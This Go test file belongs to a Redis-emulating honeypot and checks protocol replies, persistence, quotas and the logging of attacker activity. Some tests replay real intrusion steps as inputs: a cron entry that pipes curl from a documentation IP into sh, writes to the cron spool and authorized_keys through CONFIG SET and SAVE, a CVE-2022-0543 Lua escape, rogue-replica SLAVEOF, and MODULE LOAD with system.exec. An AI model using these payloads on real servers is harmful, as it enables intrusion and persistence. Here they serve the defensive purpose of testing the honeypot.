package redis

import (
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net/netip"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/quarantine"
	"github.com/the-it-dept/honeypot/internal/services/net/wire"
	"github.com/the-it-dept/honeypot/internal/services/net/wire/wiretest"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

func TestReplies(t *testing.T) {
	t.Parallel()
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	c.Ask("PING\r\n", "+PONG\r\n")
	c.Ask("*2\r\n$4\r\nECHO\r\n$2\r\nhi\r\n", "$2\r\nhi\r\n")
	c.Ask("SET a \"b c\\n\"\r\nGET a\r\nGET miss\r\n", "+OK\r\n$4\r\nb c\n\r\n$-1\r\n")
	c.Ask("FLUSHALL\r\nDBSIZE\r\nSET k 1 EX 100\r\nTTL k\r\nKEYS *\r\nTYPE k\r\nINCR k\r\n", "+OK\r\n:0\r\n+OK\r\n:100\r\n*1\r\n$1\r\nk\r\n+string\r\n:2\r\n")
	c.Ask("SELECT 99\r\n", "-ERR DB index is out of range\r\n")
	c.Ask("GET\r\n", "-ERR wrong number of arguments for 'get' command\r\n")
	c.Ask("FOO a\r\n", "-ERR unknown command 'FOO', with args beginning with: 'a' \r\n")
	c.Ask("CONFIG GET dir\r\n", "*2\r\n$3\r\ndir\r\n$14\r\n/var/lib/redis\r\n")
	c.Ask("ROLE\r\n", "*3\r\n$6\r\nmaster\r\n:0\r\n*0\r\n")
	c.Ask("EVAL \"return 1\" 0\r\nEVAL \"return redis.call('get',KEYS[1])\" 1 k\r\n", ":1\r\n$1\r\n2\r\n")
	c.Ask("RPUSH l a b c\r\nLRANGE l 0 -2\r\nHSET h f v\r\nHGETALL h\r\nGET h\r\n", ":3\r\n*2\r\n$1\r\na\r\n$1\r\nb\r\n:1\r\n*2\r\n$1\r\nf\r\n$1\r\nv\r\n-WRONGTYPE Operation against a key holding the wrong kind of value\r\n")
	c.Ask("MULTI\r\nGET k\r\nDBSIZE\r\nEXEC\r\n", "+OK\r\n+QUEUED\r\n+QUEUED\r\n*2\r\n$1\r\n2\r\n:3\r\n")
	c.Ask("*1\r\n$99999999999\r\n", "-ERR Protocol error: invalid bulk length\r\n")
	if rest := c.All(); rest != "" {
		t.Errorf("then said %q", rest)
	}
	c.End()
}

func TestInfoAgreesWithTheMachine(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	c := wiretest.Dial(t, wiretest.With(t, New, d), "redis")
	c.Send("INFO\r\n")
	i := c.Until("db0:keys=") // the last section
	for _, w := range []string{"\r\n# Server\r\nredis_version:7.0.15\r\n", "os:Linux " + d.Machine.Versions.Kernel + " x86_64\r\n", "# Clients\r\n", "role:master\r\n", "total_system_memory_human:1.9", "\r\ninstantaneous_ops_per_sec:" + strconv.Itoa(int(d.Machine.Story.Gauge("redis/ops", 0, 5, time.Now())))} {
		if !strings.Contains(i, w) {
			t.Errorf("INFO has no %q", w)
		}
	}
	c.End()
}

// The usual way to get a cron job or a key onto a server through Redis, then CVE-2022-0543.
func TestPersistence(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	s := wiretest.With(t, New, d)
	c := wiretest.Dial(t, s, "redis")
	c.Ask("AUTH hunter2\r\nFLUSHALL\r\n", "-ERR AUTH <password> called without any password configured for the default user. Are you sure your configuration is correct?\r\n+OK\r\n")
	job := "\n\n*/1 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\n\n"
	c.Ask("*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$"+strconv.Itoa(len(job))+"\r\n"+job+"\r\n", "+OK\r\n")
	c.Ask("CONFIG SET rdbcompression no\r\nCONFIG SET dir /var/spool/cron\r\nCONFIG SET dbfilename root\r\nSAVE\r\n", "+OK\r\n+OK\r\n+OK\r\n+OK\r\n")
	c.Ask("CONFIG SET dir /root/.ssh\r\nCONFIG SET dbfilename authorized_keys\r\nBGSAVE\r\n", "+OK\r\n+OK\r\n+Background saving started\r\n")
	c.Ask("CONFIG SET dir /no/such/place\r\n", "-ERR CONFIG SET failed (possibly related to argument 'dir') - No such file or directory\r\n")
	c.Ask(`EVAL "local io_l = package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0', 'luaopen_io'); local io = io_l(); local f = io.popen('id -un', 'r'); local res = f:read('*a'); f:close(); return res" 0`+"\r\n", "-ERR user_script:1: Script attempted to access nonexistent global variable 'package' script: ")
	c.Until("\r\n")
	c.Ask("SLAVEOF 203.0.113.9 21000\r\nSLAVEOF 203.0.113.9 21000\r\n", "+OK\r\n+OK Already connected to specified master\r\n")
	c.Ask("MODULE LOAD /tmp/exp.so\r\nsystem.exec \"echo pwned\"\r\nSLAVEOF NO ONE\r\n", "+OK\r\n$6\r\npwned\n\r\n+OK\r\n")
	ev := c.End()
	wiretest.Login(t, ev, "default", "hunter2")
	for _, f := range []string{"/var/spool/cron/root", "/root/.ssh/authorized_keys"} {
		e := wiretest.Find(t, ev, "persistence.file", func(e event.Event) bool { return e.File == f })
		if v := e.Data["values"].(map[string]string); v["x"] != job {
			t.Errorf("%s: values %q", f, v)
		}
		b, err := d.Homes.For("127.0.0.1").As(0, 0).ReadFile(f)
		if err != nil || !strings.Contains(string(b), job) {
			t.Errorf("%s: not on the pretend machine: %v", f, err)
		}
	}
	if e := wiretest.Find(t, ev, event.Forward, nil); e.Data["target"] != "203.0.113.9:21000" {
		t.Errorf("forward %+v", e.Data)
	}
	wiretest.Find(t, ev, event.Command, func(e event.Event) bool { return e.Command == "echo pwned" })

	again := wiretest.Dial(t, s, "redis") // the keys are still there for the same source
	again.Ask("DBSIZE\r\nCONFIG GET dbfilename\r\n", ":1\r\n*2\r\n$10\r\ndbfilename\r\n$15\r\nauthorized_keys\r\n")
	again.End()
}

func TestPasswordMode(t *testing.T) {
	t.Parallel()
	c := wiretest.Dial(t, wiretest.Make(t, New, "auth", "password"), "redis")
	c.Ask("INFO\r\n", "-NOAUTH Authentication required.\r\n")
	c.Ask("AUTH s3cret\r\nPING\r\n", "+OK\r\n+PONG\r\n")
	wiretest.Login(t, c.End(), "default", "s3cret")
	d, _, stop := testkit.Deps()
	defer stop()
	d.Options["nosuch"] = "x"
	if _, err := New(d); err == nil {
		t.Error("an unknown option was accepted")
	}
}

func TestDumpChecksum(t *testing.T) {
	t.Parallel()
	if got := crc(0, []byte("123456789")); got != 0xe9c6d914c4b8d9ca { // the test value in Redis's own source
		t.Errorf("crc64 %x", got)
	}
}

func TestJunk(t *testing.T) {
	t.Parallel()
	s := wiretest.Make(t, New)
	wiretest.Junk(t, s, "*1000000000\r\n", "*2\r\n$3\r\nGET\r\n$-5\r\n", "*1\r\n$8388608\r\nshort", "*3\r\n$3\r\nSET\r\n:1\r\n", "SET a 'unfinished\r\n", "POST / HTTP/1.1\r\nHost: x\r\n\r\n", "SCAN 0 COUNT 99999999999999999999\r\nSCAN -1\r\nGETRANGE gateway:model -9999999999 9999999999\r\nEXPIRE gateway:model 9223372036854775807\r\nPEXPIRE gateway:model -9223372036854775808\r\nEVAL x 99\r\nEVAL x -1\r\n")
}

// A miner or a kit is often put in a key first. It is kept whole, also when there is no room for it, and when it comes
// in pieces.
func TestQuota(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	d.Quarantine = &quarantine.Store{Dir: t.TempDir()}
	c := wiretest.Dial(t, wiretest.With(t, New, d), "redis")
	big := strings.Repeat("a kit", 9<<20/5+1)[:9<<20] // of one byte over and over nothing is kept but the size
	set := func(k, v string) string {
		c.Send("*3\r\n$3\r\nSET\r\n$2\r\n" + k + "\r\n$" + strconv.Itoa(len(v)) + "\r\n" + v + "\r\n")
		return c.Until("\r\n")
	}
	if got := set("k1", big); got != "+OK\r\n" {
		t.Errorf("9 MB: %q", got)
	}
	if got := set("k2", big+"y"); !strings.HasPrefix(got, "-OOM") {
		t.Errorf("a source can store without limit: %q", got)
	}
	part := strings.Repeat("z", 49_999) + "\n"
	for i := range 3 {
		c.Ask("*3\r\n$6\r\nAPPEND\r\n$1\r\np\r\n$50000\r\n"+part+"\r\n", ":"+strconv.Itoa(50_000*(i+1))+"\r\n")
	}
	ev := c.End()
	for _, size := range []int64{9 << 20, 9<<20 + 1, 150_000} {
		if e := wiretest.Find(t, ev, event.Payload, func(e event.Event) bool { return e.Size == size }); e.Data["saved"] != true {
			t.Errorf("%d bytes are not in quarantine: %+v", size, e.Data)
		}
	}
}

// What a source did is there on its next connection, for others of its connections at once, and after a restart.
// What came of a command that was cut off is kept: the address in it may be all that there is.
func TestACutCommandIsKept(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	c.Send("*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$900\r\ncurl 198.51.100.212/half3")
	wiretest.Find(t, c.End(), event.Payload, func(e event.Event) bool {
		return strings.Contains(fmt.Sprint(e.Data["raw"]), "SET x curl 198.51.100.212/half3")
	})
}

func TestStays(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	s := wiretest.Restart(t, New, d, func(s any) {
		c := wiretest.Dial(t, s, "redis")
		c.Ask("SET mine \"a\\xff\"\r\nZADD z 1.5 m\r\nXADD s 1-1 f v\r\nLPUSH l b a\r\nHSET h f v\r\nSET t x PX 9000000\r\n", "+OK\r\n:1\r\n$3\r\n1-1\r\n:2\r\n:1\r\n+OK\r\n")
		c.Ask("SCRIPT LOAD \"return 7\"\r\nACL SETUSER ops on >pw ~* +@all\r\nCONFIG SET dbfilename x.so\r\nCONFIG SET requirepass locked\r\n", "$40\r\n"+sha1Hex("return 7")+"\r\n+OK\r\n+OK\r\n+OK\r\n")
		o := wiretest.Dial(t, s, "redis") // others are locked out, and we are not
		o.Ask("GET mine\r\n", "-NOAUTH Authentication required.\r\n")
		o.Ask("AUTH wrong\r\nAUTH ops pw\r\nGET mine\r\n", "-WRONGPASS invalid username-password pair or user is disabled.\r\n+OK\r\n$2\r\na\xff\r\n")
		o.End()
		c.Ask("PING\r\n", "+PONG\r\n")
		c.End()
	})
	c := wiretest.Dial(t, s, "redis")
	c.Ask("GET mine\r\nAUTH locked\r\nGET mine\r\nZSCORE z m\r\nXLEN s\r\nLRANGE l 0 -1\r\nHGET h f\r\n", "-NOAUTH Authentication required.\r\n+OK\r\n$2\r\na\xff\r\n$3\r\n1.5\r\n:1\r\n*2\r\n$1\r\na\r\n$1\r\nb\r\n$1\r\nv\r\n")
	c.Ask("EVALSHA "+sha1Hex("return 7")+" 0\r\nCONFIG GET dbfilename\r\nACL WHOAMI\r\n", ":7\r\n*2\r\n$10\r\ndbfilename\r\n$4\r\nx.so\r\n$7\r\ndefault\r\n")
	c.End()
}

// Clients end with QUIT, which works before a password and in a transaction too.
func TestQuit(t *testing.T) {
	t.Parallel()
	for _, option := range []string{"open", "password"} {
		for send, want := range map[string]string{"QUIT\r\nPING\r\n": "+OK\r\n", "*1\r\n$4\r\nquit\r\n*1\r\n$4\r\nPING\r\n": "+OK\r\n", "Quit now please\r\nPING\r\n": "+OK\r\n"} {
			c := wiretest.Dial(t, wiretest.Make(t, New, "auth", option), "redis")
			c.Send(send)
			if got := c.All(); got != want {
				t.Errorf("%s, %q: %q", option, send, got)
			}
			c.End()
		}
	}
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	c.Send("MULTI\r\nSET a 1\r\nQUIT\r\nEXEC\r\n")
	if got := c.All(); got != "+OK\r\n+QUEUED\r\n+OK\r\n" {
		t.Errorf("in a transaction: %q", got)
	}
	c.End()
}

// The other usual way: the library goes into a key, SAVE writes it out, and MODULE LOAD runs it.
func TestModule(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	c := wiretest.Dial(t, wiretest.With(t, New, d), "redis")
	so := "\x7fELF" + strings.Repeat("\x00\x01evil", 40)
	c.Ask("FLUSHALL\r\n*3\r\n$3\r\nSET\r\n$1\r\nm\r\n$"+strconv.Itoa(len(so))+"\r\n"+so+"\r\n", "+OK\r\n+OK\r\n")
	c.Ask("CONFIG SET dir /tmp\r\nCONFIG SET dbfilename exp.so\r\nSAVE\r\nMODULE LOAD /tmp/nope.so\r\nMODULE LOAD /tmp/exp.so\r\nsystem.exec \"echo pwned\"\r\n", "+OK\r\n+OK\r\n+OK\r\n-ERR Error loading the extension. Please check the server logs.\r\n+OK\r\n$6\r\npwned\n\r\n")
	c.Ask("system.exec \"id -un\"\r\n", "$5\r\nroot\n\r\n") // as whom ps shows the server
	c.Ask("MODULE LIST\r\nMODULE UNLOAD system\r\nsystem.exec id\r\n", "*1\r\n*4\r\n$4\r\nname\r\n$6\r\nsystem\r\n$3\r\nver\r\n:1\r\n+OK\r\n-ERR unknown command 'system.exec', with args beginning with: 'id' \r\n")
	e := wiretest.Find(t, c.End(), "redis.module_load", func(e event.Event) bool { return e.Data["accepted"] == true })
	b, err := d.Homes.For("127.0.0.1").As(0, 0).ReadFile("/tmp/exp.so")
	if sum := sha256.Sum256(b); err != nil || !strings.Contains(string(b), so) || e.Data["sha256"] != hex.EncodeToString(sum[:]) {
		t.Errorf("the library is not kept: %v %+v", err, e.Data)
	}
}

// A replica gets the database, which is how redis-cli --rdb copies one.
func TestSync(t *testing.T) {
	t.Parallel()
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	c.Ask("FLUSHALL\r\nSET k hello\r\n", "+OK\r\n+OK\r\n")
	c.Send("PSYNC ? -1\r\n")
	if l := c.Until("\r\n"); !strings.HasPrefix(l, "+FULLRESYNC ") || len(l) != len("+FULLRESYNC ")+40+len(" 0\r\n") {
		t.Errorf("PSYNC: %q", l)
	}
	n, err := strconv.Atoi(strings.Trim(c.Until("\r\n"), "$\r\n"))
	if err != nil {
		t.Fatal(err)
	}
	b := c.Read(n)
	if !strings.HasPrefix(string(b), "REDIS0010") || !strings.Contains(string(b), "\x00\x01k\x05hello") || crc(0, b[:n-8]) != binary.LittleEndian.Uint64(b[n-8:]) {
		t.Errorf("dump %q", b)
	}
	c.End()
}

// Two connections of one source hear each other.
func TestPublish(t *testing.T) {
	t.Parallel()
	s := wiretest.Make(t, New)
	sub, mon, pub := wiretest.Dial(t, s, "redis"), wiretest.Dial(t, s, "redis"), wiretest.Dial(t, s, "redis")
	sub.Ask("SUBSCRIBE news\r\nPSUBSCRIBE n*\r\nPING\r\nGET x\r\n", "*3\r\n$9\r\nsubscribe\r\n$4\r\nnews\r\n:1\r\n*3\r\n$10\r\npsubscribe\r\n$2\r\nn*\r\n:2\r\n*2\r\n$4\r\npong\r\n$0\r\n\r\n-ERR Can't execute 'get': only (P|S)SUBSCRIBE / (P|S)UNSUBSCRIBE / PING / QUIT / RESET are allowed in this context\r\n")
	mon.Ask("MONITOR\r\n", "+OK\r\n")
	pub.Ask("PUBLISH news hi\r\nPUBSUB NUMSUB news\r\n", ":2\r\n*2\r\n$4\r\nnews\r\n:1\r\n")
	sub.Ask("", "*3\r\n$7\r\nmessage\r\n$4\r\nnews\r\n$2\r\nhi\r\n*4\r\n$8\r\npmessage\r\n$2\r\nn*\r\n$4\r\nnews\r\n$2\r\nhi\r\n")
	if l := mon.Until("\r\n"); !strings.HasSuffix(l, `] "PUBLISH" "news" "hi"`+"\r\n") && !strings.HasSuffix(l, `] "publish" "news" "hi"`+"\r\n") {
		t.Errorf("MONITOR %q", l)
	}
	for _, c := range []*wiretest.Client{sub, mon, pub} {
		c.End()
	}
}

// WATCH sees what another connection does, and MULTI refuses as a whole.
func TestTransaction(t *testing.T) {
	t.Parallel()
	s := wiretest.Make(t, New)
	a, b := wiretest.Dial(t, s, "redis"), wiretest.Dial(t, s, "redis")
	a.Ask("SET k 1\r\nWATCH k\r\nMULTI\r\nINCR k\r\n", "+OK\r\n+OK\r\n+OK\r\n+QUEUED\r\n")
	b.Ask("SET k 5\r\n", "+OK\r\n")
	a.Ask("EXEC\r\nGET k\r\nMULTI\r\nNOSUCH\r\nEXEC\r\n", "*-1\r\n$1\r\n5\r\n+OK\r\n-ERR unknown command 'NOSUCH', with args beginning with: \r\n-EXECABORT Transaction discarded because of previous errors.\r\n")
	b.Ask("CLIENT KILL TYPE normal\r\n", ":1\r\n")
	if rest := a.All(); rest != "" {
		t.Errorf("a killed client got %q", rest)
	}
	a.End()
	b.End()
}

// A script may loop and build as it likes; each ends, and one that failed is on record.
func TestScripts(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	c := wiretest.Dial(t, wiretest.With(t, New, d), "redis")
	c.Ask(`EVAL "local t = {} t[1] = t return t" 0`+"\r\nPING\r\n", strings.Repeat("*1\r\n", 201)+"-ERR reached lua stack limit\r\n+PONG\r\n")
	c.Ask(`EVAL "local s = 'x' while true do s = s..s end" 0`+"\r\n", "-ERR Script killed by user")
	c.Until("\r\n")
	ev := c.End()
	wiretest.Find(t, ev, "redis.script_failed", nil)
}

func FuzzLoad(f *testing.F) {
	x := direct(f)
	for _, l := range []string{"SET a b EX 100", "ZADD z 1 a", "XADD s 1-1 a b", "ACL SETUSER u on >x +get", "SCRIPT LOAD \"return 1\"", "MULTI"} {
		x.say(f, l)
	}
	f.Add(x.st.Save(), "")
	f.Add([]byte("{}"), x.st.db[0]["a"].payload())
	f.Fuzz(func(t *testing.T, b []byte, p string) {
		x := direct(t)
		x.st.Load(b)
		_, _ = parsePayload(p)
		for _, l := range []string{"DBSIZE", "XRANGE s - +", "ZRANGE z 0 -1 WITHSCORES", "ACL LIST", "ACL SETUSER u +@all", "SORT z", "INFO", "SAVE", "CONFIG GET *"} {
			x.say(t, l)
		}
	})
}

func FuzzRead(f *testing.F) {
	for _, s := range []string{"*2\r\n$3\r\nGET\r\n$1\r\na\r\n", "PING\r\n", `SET "a\x41\n" 'b\'c'` + "\r\n", "*-1\r\n", "*1\r\n$0\r\n\r\n"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		r := wire.NewReader(strings.NewReader(s))
		defer r.Release()
		for {
			if _, err := read(r); err != nil {
				return
			}
		}
	})
}

func FuzzServe(f *testing.F) {
	for _, s := range []string{"KEYS [a-z\\]*\r\nSCAN 0 MATCH * COUNT 3 TYPE string\r\n", "HELLO\r\nHELLO 3 AUTH a b SETNAME c\r\nCOMMAND INFO get x\r\n", "EVAL \"return redis.call('set','a',ARGV[1])\" 0 z\r\nSETEX a 10 b\r\n", "SUBSCRIBE a\r\nPING\r\nUNSUBSCRIBE\r\nMONITOR\r\nXADD s * a b\r\nXREAD STREAMS s 0\r\nDUMP s\r\n", "ZADD z 1 a 2 b\r\nZRANGEBYSCORE z (1 +inf LIMIT 0 1\r\nSORT z ALPHA\r\nBITFIELD k SET u8 0 255\r\nACL SETUSER a +@read ~*\r\n", "MULTI\r\nLPUSH q 1\r\nLPOP q\r\nEXEC\r\n"} {
		f.Add([]byte(s))
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(t *testing.T, b []byte) {
		if l := strings.ToLower(string(b)); strings.Contains(l, "sleep") {
			return
		}
		s, _ := New(d)
		wiretest.Script(t, s.(svc.Service), b)
	})
}

// The machine's own counters move with the clock, stop with the model server, and are left alone once somebody else has
// written there.
func TestTheMachineWritesItsKeys(t *testing.T) {
	t.Parallel()
	d, _, stop := testkit.Deps()
	defer stop()
	m, src := d.Machine, netip.MustParseAddr("198.51.100.77")
	now := time.Now().UTC().Truncate(24 * time.Hour).Add(9 * time.Hour)
	if m.Boot.After(now.Add(-time.Hour)) {
		now = m.Boot.Add(3 * time.Hour)
	}
	s := newStore(m, &wire.Quota{}, false)
	read := func(at time.Time) int {
		s.tick(d, src, at)
		n, _ := strconv.Atoi(s.db[0][usageKey(m, at)].s)
		return n
	}
	a, b := read(now), read(now.Add(5*time.Minute))
	if a <= 0 || b-a < 100_000 || b-a > 3_000_000 {
		t.Errorf("%d tokens became %d in five minutes", a, b)
	}
	if u := s.db[0][utilKey(m)].l; len(u) != 16 || u[1] == "0" {
		t.Errorf("cards %v", u)
	}
	s.put(0, usageKey(m, now), &value{kind: "string", s: "mine"})
	if read(now.Add(10 * time.Minute)); s.db[0][usageKey(m, now)].s != "mine" {
		t.Error("what a source wrote was overwritten")
	}
}
